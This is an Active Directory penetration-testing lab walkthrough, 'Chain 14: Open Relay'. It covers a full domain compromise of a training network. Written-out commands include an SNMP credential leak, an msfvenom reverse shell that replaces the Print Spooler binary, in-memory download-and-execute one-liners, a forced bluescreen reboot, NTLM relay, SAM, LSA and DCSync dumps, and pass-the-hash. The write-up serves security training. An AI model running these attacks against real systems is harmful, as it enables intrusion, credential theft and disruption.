# Chain 14: Open Relay

> Read a credential off an SNMP process list, own a client by replacing a SYSTEM service binary, then coerce the DC into a relay that unravels the domain.

**Tags:** SNMP Enumeration, WinRM, SeTakeOwnershipPrivilege, Service Binary Hijack, Invoke-BSOD, Authentication Coercion, NTLM Relay, SAM/LSA Dump, ForceChangePassword, DCSync, Pass-the-Hash

**Domain:** `hackerblueprint.local` · **Machines:** DC01 (`10.0.2.9`), CLIENT-1, CLIENT-2
**Starting credential:** `a.reyes : Autumn2024!`

> [!note] Setup
> Make sure you've completed the steps in **AD Chain 14 – Setup Guide** before starting. The DC is static at `10.0.2.9`; clients use DHCP and are written `<CLIENT-1>` and `<CLIENT-2>`, with your Kali NAT address as `<kali-ip>`.

---

## Attack Flow (overview)

1. `a.reyes` reads CLIENT-1's SNMP running-process command lines and finds the FleetMonitor agent leaking `m.okafor : Wint3r#Fleet9`.
2. `m.okafor` has WinRM and **SeTakeOwnershipPrivilege** on CLIENT-1. Seize the auto-start Print Spooler binary (`spoolsv.exe`), swap in a reverse-shell payload, and reboot with Invoke-BSOD (a normal restart is denied) so the Spooler runs it as SYSTEM on boot and connects back to your listener (**CLIENT-1 flag**).
3. Drop a `.job` in `\\CLIENT-1\Deploy` whose `SourcePath` is a UNC to Kali. The DC's `ReportCollector` task (`svc.report`) authenticates to you; relay it to CLIENT-2 (SMB signing off) and dump its SAM for Megan's local-admin hash (**CLIENT-2 flag**).
4. Use Megan's hash to pull CLIENT-2's LSA secrets: `_SC_DeployAgent` gives `svc.deploy : D3pl0y#Svc2024`.
5. `svc.deploy` has **ForceChangePassword** on `t.abara`, who is in `ADConnect Operators` (DCSync rights). Reset `t.abara`, DCSync the Administrator hash, and pass-the-hash to DC01 for SYSTEM on the DC. **Domain compromised.**

---

## Attack Chain

### Step 0: Host Discovery

The DC is static at `10.0.2.9`; the two clients use DHCP. Sweep the segment with your starting credential:

**Kali**
```
netexec smb 10.0.2.0/24 -u a.reyes -p 'Autumn2024!'
```

The sweep returns DC01 (`10.0.2.9`), CLIENT-1 (`10.0.2.137`), CLIENT-2 (`10.0.2.138`), all in `hackerblueprint.local`. Note `signing:False` on the clients — that is what makes the relay in Step 3 possible.

Save the three host IPs to a file called `ips`, one per line (reused here and for the relay in Step 3). Then run a full TCP scan, plus a UDP scan for SNMP (the first stage is SNMP over UDP 161, which a TCP scan will not reveal):

```
nmap -v --open -sV -iL ips -Pn -p-
sudo nmap -sU -p 161 10.0.2.0/24 --open
```

The TCP scan maps services per host; the UDP scan confirms SNMP (161/udp) is open on CLIENT-1.

> **Tip:** Your client IPs will differ. The rest of this document writes them as `<CLIENT-1>` and `<CLIENT-2>`, and your Kali NAT address as `<kali-ip>`.

---

### Step 1: SNMP Leak → m.okafor

CLIENT-1 runs SNMP and answers on the default `public` community. The Host Resources MIB exposes the command line of every running process (`hrSWRunParameters`, OID `1.3.6.1.2.1.25.4.2.1.5`). A FleetMonitor agent runs as a long-lived PowerShell process with a credential on its command line, so SNMP hands it to you in cleartext. No cracking.

First find a readable community (onesixtyone ships its own small dict that already contains `public`):

**Kali**
```
onesixtyone -c /usr/share/doc/onesixtyone/dict.txt <CLIENT-1>
```

Brute-forces the SNMP community string and confirms `public` is valid.

Then walk the device with that community. A good general one-liner keeps the readable STRING values and drops the hex noise, so a credential on a process command line stands out:

```
snmpwalk -v2c -c public <CLIENT-1> | grep -i string | grep -vi 'Hex-STRING'
```

You can also walk just the running-process command lines and grep for likely credential keywords:

```
snmpwalk -v2c -c public <CLIENT-1> 1.3.6.1.2.1.25.4.2.1.5 \
   | grep -Ei 'user|pass|pwd|cred|blueprint'
```

The `hrSWRunParameters` walk discloses the `fmagent.ps1` command line, leaking the user `HACKERBLUEPRINT\m.okafor` and the password `Wint3r#Fleet9` in cleartext.

**Result:** `m.okafor : Wint3r#Fleet9`

> **Tip:** If snmpwalk returns nothing, confirm the community with onesixtyone first, and remember SNMP is UDP — a missed UDP scan or a host firewall is the usual reason it looks closed.

---

### Step 2: WinRM, then SeTakeOwnership → SYSTEM on CLIENT-1

`m.okafor` can log in over WinRM and holds **SeTakeOwnershipPrivilege**. That privilege lets you take ownership of any file on the host, including a SYSTEM-owned service binary; you then grant yourself write and replace it, and when the service next runs, your replacement executes as LocalSystem.

**Kali**
```
evil-winrm -i <CLIENT-1> -u m.okafor -p 'Wint3r#Fleet9'
```

In the shell, confirm your privileges (look for `SeTakeOwnershipPrivilege`):

**CLIENT-1 (evil-winrm)**
```
whoami /all
```

Rather than eyeball the token, you can let PrivescCheck (itm4n/PrivescCheck) enumerate the escalation paths for you. Serve `PrivescCheck.ps1` from the Kali web root you are already running and pull it into memory; it flags this exact `SeTakeOwnershipPrivilege` path automatically:

```
wget -useb <kali-ip>/PrivescCheck.ps1|iex;Invoke-PrivescCheck
```

PrivescCheck flags `SeTakeOwnershipPrivilege` as present and enabled on CLIENT-1 for `m.okafor`, a high-severity escalation path.

Targeting the Print Spooler tends to be the preferred method for `SeTakeOwnershipPrivilege`. It is usually available by default, runs as `LocalSystem`, and is set to auto-start, so a single reboot triggers our payload. Confirm its binary path:

```
sc.exe qc spooler
```

The binary is `C:\Windows\System32\spoolsv.exe`, `START_TYPE: AUTO_START`, `SERVICE_START_NAME: LocalSystem`.

On Kali, build a reverse-shell payload named `spoolsv.exe` and serve it over a simple web server:

**Kali**
```
msfvenom -p windows/x64/shell_reverse_tcp \
   LHOST=<kali-ip> LPORT=443 \
   -f exe -o spoolsv.exe

python3 -m http.server 80
```

In a second Kali terminal, start a listener on the same port to catch the SYSTEM shell when the service fires:

```
rlwrap nc -lvnp 443
```

Back in the evil-winrm session, take ownership of the real `spoolsv.exe` and grant yourself full control over it. You also have to own and grant yourself full control on the parent directory `C:\Windows\System32\` itself, because moving the original binary aside and writing a new one in its place are directory-level writes, not edits to the file:

**CLIENT-1 (evil-winrm)**
```
takeown /f C:\Windows\System32\spoolsv.exe
takeown /f C:\Windows\System32\
icacls.exe C:\Windows\System32\spoolsv.exe /grant m.okafor:F
icacls.exe C:\Windows\System32\ /grant m.okafor:F
```

Now move the original binary aside and pull your replacement down from Kali into its place:

```
move C:\Windows\System32\spoolsv.exe C:\Windows\System32\spoolsv1.exe
wget <kali-ip>/spoolsv.exe -o C:\Windows\System32\spoolsv.exe
```

Now reboot so the auto-start Spooler launches your `spoolsv.exe` as SYSTEM. Try the normal restart first:

```
restart-computer
```

Even though `SeShutdownPrivilege` shows as Enabled, the restart is refused over WinRM with "Access denied". This is not uncommon from an evil-winrm session; the same reboot usually works fine over RDP. Rather than chase it, force the reboot with the public Invoke-BSOD script (peewpw/Invoke-BSOD). On Kali, download it into the same web root you are already serving:

**Kali**
```
wget https://raw.githubusercontent.com/peewpw/Invoke-BSOD/master/Invoke-BSOD.ps1
```

Then, from the WinRM shell, pull it off Kali and run it in memory. It deliberately bugchecks the host, which forces a reboot — exactly the restart you need, with no shutdown privilege required:

**CLIENT-1 (evil-winrm)**
```
wget -useb <kali-ip>/Invoke-BSOD.ps1|iex;Invoke-BSOD
```

The WinRM session drops as the host crashes and reboots. On the way back up, the auto-start Spooler runs your `spoolsv.exe` as SYSTEM, and it connects straight back to your nc listener. The reverse shell connects from CLIENT-1 (`10.0.2.137`) to the Kali listener on 443, and `whoami` returns `nt authority\system`.

From that SYSTEM shell, add `m.okafor` to the local Administrators group (you need this in Step 3: the Deploy folder does not grant a plain user write, so you cannot drop the coercion job until `m.okafor` is an admin), and read the CLIENT-1 flag:

**CLIENT-1 (SYSTEM shell)**
```
whoami
net localgroup administrators m.okafor /add
type C:\Users\Public\Desktop\proof.txt
```

**Result:** SYSTEM (`nt authority\system`) on CLIENT-1, and `m.okafor` added to local admins (first flag in `proof.txt`).

> **Tip:** The custom FleetMonitor service (`C:\Program Files\FleetMonitor\fmsvc.exe`, also LocalSystem) is another SeTakeOwnership target: `m.okafor` can start and stop it, so you can trigger your replacement by restarting the service instead of rebooting the host.

---

### Step 3: Coerce the DC Collector, Relay to CLIENT-2

The domain controller runs a scheduled task, `ReportCollector`, as `svc.report`. Every ~2 minutes it scans `\\CLIENT-1\Deploy` for `*.job` files and reads each file's `SourcePath=`. If you drop a `.job` whose `SourcePath` is a UNC to your Kali box, the task authenticates to you as `svc.report`. `svc.report` is a local admin on CLIENT-2, and CLIENT-2 has SMB signing off, so you relay that authentication straight to CLIENT-2 and dump its secrets. The auth originates on DC01 and is relayed to CLIENT-2 (two different hosts), so this is not a blocked reflection.

Optionally confirm the coercion fires at all with Responder in analyze-only mode (passive: it watches, it does not poison or relay). Watch for an inbound SMB auth from DC01:

**Kali**
```
sudo responder -I eth0 -A
```

Then run the relay. Stop Responder first if you used it, since both want port 445. The `-tf` flag takes a target file: a plain text file (here called `ips`) with the two client IPs, one per line. The relay only succeeds against the host where `svc.report` is a local admin (CLIENT-2); the other just returns access denied. This impacket version dumps the target's local SAM; sudo is required because ntlmrelayx binds port 445:

```
sudo impacket-ntlmrelayx -tf ips -smb2support -dh
```

Now plant the coercion job. The `Deploy` share already holds a `sample.job` template that the ReportCollector reads. Grab it, and edit its `SourcePath` to point at a UNC on your Kali box. The manifest looks like this:

```
; FleetDeploy job manifest
; The ReportCollector service account enumerates each SourcePath listed below every run.
; Add one SourcePath per job file. UNC or local paths are both accepted.
JobName=NightlyInventory
SourcePath=\\<kali-ip>\x
Enabled=1
```

Use your Kali IP, not a hostname. This lab has no LLMNR/NBT-NS poisoning, so a name like `\\KALI\x` would never resolve. The share (`x`) does not have to exist: the authentication you relay happens during SMB session setup, before any share is opened.

The `Deploy` folder's permissions only grant Domain Users read and execute, so a plain `m.okafor` cannot write a job there (a direct write returns Access denied). This is exactly why you promoted `m.okafor` to local admin in Step 2. As a local admin, upload your edited `sample.job` with impacket-smbclient (`use deploy` selects the share, `put` uploads):

```
impacket-smbclient 'm.okafor':'Wint3r#Fleet9'@<CLIENT-1>
use deploy
put sample.job
```

Wait up to ~2 minutes. When `ReportCollector` next runs, ntlmrelayx catches `svc.report`'s authentication from DC01 (`10.0.2.9`), relays it to CLIENT-2 (`.138`), and dumps its SAM. The active local admin is **Megan** (RID 1003); the built-in Administrator is blank, so use Megan's hash.

The SAM dump does not include the service account's secret. Use Megan's recovered local-admin hash to dump CLIENT-2's LSA secrets, where the DeployAgent service stored its credential:

```
netexec smb <CLIENT-2> -u Megan -H <megan-nthash> --local-auth --lsa
```

Dumping CLIENT-2's LSA secrets reveals the DeployAgent service credential `HACKERBLUEPRINT\svc.deploy : D3pl0y#Svc2024` in cleartext.

**Result:** `svc.deploy : D3pl0y#Svc2024`

Megan's hash is a local admin on CLIENT-2, so pass-the-hash to read the CLIENT-2 flag:

```
impacket-psexec -hashes :<megan-nthash> Megan@<CLIENT-2>
type C:\Users\Public\Desktop\proof.txt
```

**Result:** SYSTEM on CLIENT-2 (second flag in `proof.txt`).

> **Tip:** A SAM dump gives local account hashes only; a service account's cleartext password lives in **LSA secrets** (`_SC_<service>`). Always follow a SAM dump with an LSA dump when a custom service is present.

---

### Step 4: svc.deploy Resets t.abara (ForceChangePassword)

Collect the graph with an account you now hold; the useful ACL edge is clear: `svc.deploy` has **ForceChangePassword** on `t.abara`, and `t.abara` is a member of `ADConnect Operators`. Run the netexec BloodHound collector, then load the data into BloodHound CE:

**Kali**
```
netexec ldap 10.0.2.9 -u svc.deploy -p 'D3pl0y#Svc2024' \
   --bloodhound --collection All --dns-server 10.0.2.9

cp /root/.nxc/logs/*_bloodhound.zip /tmp
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker-compose pull && docker-compose up -d
docker-compose logs bloodhound | grep -i passw
```

Browse to `http://localhost:8080`, log in, upload the zip from `/tmp`, and mark your owned accounts. The outbound rights on `svc.deploy` show the edge that matters: a `ForceChangePassword` on `t.abara`, who is a member of `ADConnect Operators`. (`svc.deploy` also holds ForceChangePassword on `svc.legacy`, which is disabled — a dead end. The `a.reyes` GenericWrite on FILE02 and Workstation-Admins GenericAll on the Quarantine OU branches are rabbit holes.)

`ForceChangePassword` lets you set `t.abara`'s password without knowing the old one:

```
net rpc password t.abara 'newP@ssword2022' \
   -U 'hackerblueprint.local/svc.deploy%D3pl0y#Svc2024' \
   -S 10.0.2.9
```

Confirm the new password works:

```
netexec smb 10.0.2.9 -u t.abara -p 'newP@ssword2022'
```

**Result:** `t.abara : newP@ssword2022` (member of ADConnect Operators)

> **Tip:** `net rpc password` is already on Kali and needs nothing extra. Account-complexity is relaxed in this lab, so the exact new password does not matter; pick one you will remember — but see the Chain 15 note about not embedding the account name.

---

### Step 5: DCSync to Administrator, then DC01

`ADConnect Operators` has been granted `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` on the domain object, which together are exactly the DCSync right. `t.abara` is `MemberOf ADCONNECT OPERATORS` and is now yours, so DCSync the domain and take the Administrator hash:

**Kali**
```
impacket-secretsdump t.abara:newP@ssword2022@10.0.2.9
```

Take the Administrator NT hash from the dump, then pass-the-hash to DC01 for a SYSTEM shell:

```
impacket-psexec administrator@10.0.2.9 -hashes :<administrator-nthash>
```

On DC01, confirm SYSTEM and read the final flag:

**DC01 (SYSTEM shell)**
```
whoami
type C:\Users\Administrator\Desktop\proof.txt
```

**Result:** SYSTEM on DC01; the final flag is in the Administrator desktop `proof.txt`. **Domain compromised.**

> **Tip:** DCSync needs only the two `DS-Replication-Get-Changes[-All]` rights on the domain object — group membership that grants them (like `ADConnect Operators`) is as good as being a Domain Admin for dumping hashes.

---

## Rabbit Holes

The graph and the file shares contain dead ends. None of them reach the goal. Recognizing why each one fails is part of the exercise.

| Rabbit hole | Why it fails |
|-------------|--------------|
| `svc.sql` Kerberoast (`MSSQLSvc/sqlhost` SPN) | Enabled and roastable, but the password is not in rockyou, so the TGS hash never cracks. |
| `svc.backup` AS-REP roast | Pre-auth is off, so it is roastable, but the account is disabled. |
| `svc.deploy` ForceChangePassword on `svc.legacy` | A real ACL edge, but `svc.legacy` is disabled, so resetting it gets you nothing. |
| GPP cpassword in SYSVOL (Services.xml) | Decrypts with the public AES key to `svc.legacy / L3gacy#Deploy7`, but that account is disabled. |
| NETLOGON `map-archive.bat` | References `\\FILE02\archive$` with `svc.legacy`'s creds; FILE02 is a stale, disabled computer. |
| `AssetAgent.exe` in `\\CLIENT-1\Deploy` | `strings` shows a bare `password=` config key with no value — a label, not a secret. |
| `r.morgan` in Backup Operators | Looks like an NTDS.dit path, but her credentials are never obtainable anywhere. |
| Workstation-Admins GenericAll on Quarantine OU | The OU is empty. |
| `a.reyes` GenericWrite on `FILE02$` | FILE02$ is stale/disabled and MachineAccountQuota is 0, so there is no RBCD or shadow-credential path. |

---

## Key Techniques Used
- SMB subnet sweep + full TCP and targeted UDP (SNMP) scanning
- SNMP enumeration of process command lines (`hrSWRunParameters`) for a leaked credential (onesixtyone, snmpwalk)
- WinRM access and privilege enumeration (`whoami /all`, PrivescCheck)
- SeTakeOwnershipPrivilege abuse: service-binary hijack of the Print Spooler (`takeown`, `icacls`, binary swap)
- Forced reboot without SeShutdownPrivilege (Invoke-BSOD)
- Local admin promotion to enable a share write
- Authentication coercion via a `.job` `SourcePath` UNC (ReportCollector scheduled task)
- NTLM relay to a no-signing host (`ntlmrelayx`) + SAM dump
- LSA secrets dump for a service credential
- Pass-the-hash (`impacket-psexec`)
- ForceChangePassword ACL abuse (`net rpc password`)
- DCSync via ADConnect Operators replication rights (`secretsdump`) → PtH to DC

## Credentials Collected

| Account | Password/Hash | Source |
|---------|--------------|--------|
| a.reyes | Autumn2024! | Starting credentials |
| m.okafor | Wint3r#Fleet9 | SNMP process-command-line leak (FleetMonitor agent) |
| Megan | NTLM hash | SAM dump via NTLM relay to CLIENT-2 (local admin) |
| svc.deploy | D3pl0y#Svc2024 | CLIENT-2 LSA secrets (`_SC_DeployAgent`) |
| t.abara | newP@ssword2022 | ForceChangePassword reset (member of ADConnect Operators) |
| Administrator | NTLM hash (via DCSync) | secretsdump as t.abara |

---

## Source

![](../Attachments/chain14.pdf)
